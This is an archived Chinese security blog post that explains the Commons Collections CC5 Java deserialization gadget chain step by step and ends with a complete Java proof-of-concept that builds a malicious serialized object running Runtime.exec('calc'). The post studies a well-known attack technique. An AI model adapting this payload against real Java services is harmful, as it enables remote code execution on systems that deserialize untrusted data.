---
title: Java反序列化CC5链
author: Dre4m
blog_name: Dre4m
blog_url: https://dre4m017.github.io/
source_url: https://dre4m017.github.io/post/java-deserialize-cc5-chain-ntewa.html
published_at: '2025-09-29'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- Java安全
- web
summary: 'Java反序列化CC5链总览12345678910111213141516Gadget chain: ObjectInputStream.readObject() BadAttributeValueExpException.readObject()
  TiedMapEntry.toString()'
license: 版权归原作者所有
content_hash: sha256:30b2912004c93ce5a0d4a858ec09f833890c155140c4ab5c38e38bab24d9a2b0
---

> **原文标题**：Java反序列化CC5链
> **作者 / 博客**：Dre4m（[Dre4m](https://dre4m017.github.io/)）
> **原文链接**：<https://dre4m017.github.io/post/java-deserialize-cc5-chain-ntewa.html>
> **发布日期**：2025-09-29 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 总览

```java
Gadget chain:
        ObjectInputStream.readObject()
            BadAttributeValueExpException.readObject()
                TiedMapEntry.toString()
                    LazyMap.get()
                        ChainedTransformer.transform()
                            ConstantTransformer.transform()
                            InvokerTransformer.transform()
                                Method.invoke()
                                    Class.getMethod()
                            InvokerTransformer.transform()
                                Method.invoke()
                                    Runtime.getRuntime()
                            InvokerTransformer.transform()
                                Method.invoke()
                                    Runtime.exec()
```

# 分析

## LazyMap

这一条跟CC1有点像，回顾一下CC1

```java
Gadget chain:
		ObjectInputStream.readObject()
			AnnotationInvocationHandler.readObject()
				Map(Proxy).entrySet()
					AnnotationInvocationHandler.invoke()
						LazyMap.get()
							ChainedTransformer.transform()
								ConstantTransformer.transform()
								InvokerTransformer.transform()
									Method.invoke()
										Class.getMethod()
								InvokerTransformer.transform()
									Method.invoke()
										Runtime.getRuntime()
								InvokerTransformer.transform()
									Method.invoke()
										Runtime.exec()
```

后半段都是一样的，只不过 调用 LazyMap.get()用的是 TiedMapEntry.toString()触发的

跟进一下`LazyMap`​，触发点依旧是get，看一下factory的赋值。

![image](./images/01.webp)

私有方法不能直接需改，看一下`decorate`​方法，factory在此处赋值。

![image](./images/02.webp)

## TiedMapEntry

把封装好的chainedTransformer放在factory.decorate()里面就可以了，接下来我们需要找一下谁调用了get方法

![image](./images/03.webp)

看一下`getKey()`​和`getValue()`​

​`getKey()`​直接返回key，`getValue()`​如下图

![image](./images/04.webp)

看一下`TiedMapEntry`​构造函数

![image](./images/05.webp)

参数都可控

## BadAttributeValueExpException

接下来要找谁的readObject调用了toString()，toString()也有很多，最后定位到`BadAttributeValueExpException`​

![image](./images/06.webp)

这里注意，由于构造函数在构造时会直接调用 toString()

![image](./images/07.webp)

所以我们应该先传入一个随便的类型，然后通过反射修改 val属性为 我们构造的TiedMapEntry，这样的话，反序列化时才会调用TiedMapEntry 生成序列化数据时不会调用链子

# EXP

```java
package org.example;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.keyvalue.TiedMapEntry;
import org.apache.commons.collections.map.LazyMap;

import javax.management.BadAttributeValueExpException;
import java.io.*;
import java.lang.reflect.Field;
import java.util.HashMap;
import java.util.Map;

public class CC5Test {
    public static void main(String[] args) throws Exception{
        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod",new Class[]{String.class,Class[].class},new Object[]{"getRuntime",null}),
                new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, null}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"})
        };

        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);
        //chainedTransformer.transform(Runtime.class);

        HashMap<Object, Object> map = new HashMap<>();
        Map<Object,Object> lazyMap = LazyMap.decorate(map,chainedTransformer);

        TiedMapEntry tiedMapEntry = new TiedMapEntry(lazyMap, "aaa");

        BadAttributeValueExpException badAttributeValueExpException = new BadAttributeValueExpException(1);
        Class c = badAttributeValueExpException.getClass();
        Field val = c.getDeclaredField("val");
        val.setAccessible(true);
        val.set(badAttributeValueExpException,tiedMapEntry);

        serialize(badAttributeValueExpException);
        unserialize("ser.bin");
    }
    public static void serialize(Object obj) throws IOException {
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("ser.bin"));
        oos.writeObject(obj);
        oos.close();
    }

    public static Object unserialize(String filename) throws IOException, ClassNotFoundException {
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream(filename));
        Object obj = ois.readObject();
        return obj;
    }
}
```

![image](./images/08.webp)
